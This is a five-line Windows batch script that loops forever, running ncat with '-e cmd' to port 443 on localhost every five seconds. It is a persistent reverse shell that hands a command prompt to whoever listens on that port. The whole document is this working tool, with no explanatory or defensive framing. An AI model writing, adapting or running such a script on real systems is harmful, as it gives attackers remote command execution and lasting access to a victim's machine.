@echo off
:boucle
ncat localhost 443 -e cmd
timeout /t 5 >nul
goto boucle